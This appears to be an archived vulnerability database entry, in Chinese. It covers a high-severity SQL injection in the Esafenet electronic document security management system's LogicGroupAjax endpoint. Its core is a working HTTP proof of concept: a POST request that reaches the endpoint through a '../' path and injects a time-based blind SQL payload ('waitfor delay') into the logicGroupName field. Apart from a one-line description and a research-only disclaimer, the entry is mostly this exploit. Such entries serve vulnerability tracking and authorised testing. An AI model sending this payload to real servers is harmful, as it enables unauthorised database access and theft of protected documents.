---
title: 亿赛通电子文档安全管理系统 LogicGroupAjax SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-05-22'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/04a1df53-59a3-4f45-82c4-c56532479e6e
biupoc_url: https://poc.biu.life/ti/v24zFPFeg6SIMAEQJgZ6O56Oe_EXlld8FlHRLcQ88E_Vn_sH3rzqv7VcXcJC_mQY_4Rmf7-rMUoO6Kge8hqNpAUjJXGsPGwJm9TzIm4gU5fkklEdqEND4CfAsr5p2vEbfg
references: []
---

# 亿赛通电子文档安全管理系统 LogicGroupAjax SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v24zFPFeg6SIMAEQJgZ6O56Oe_EXlld8FlHRLcQ88E_Vn_sH3rzqv7VcXcJC_mQY_4Rmf7-rMUoO6Kge8hqNpAUjJXGsPGwJm9TzIm4gU5fkklEdqEND4CfAsr5p2vEbfg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-05-22
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统LogicGroupAjax SQL注入漏洞

## PoC

```http
POST /CDGServer3/js/../LogicGroupAjax HTTP/1.1
Host: your-ip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
Content-Type: application/x-www-form-urlencoded

command=isExist&logicGroupName=-1'waitfor delay '0:0:5'--
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统-logicgroupajax-sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统-logicgroupajax-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/04a1df53-59a3-4f45-82c4-c56532479e6e
- 无
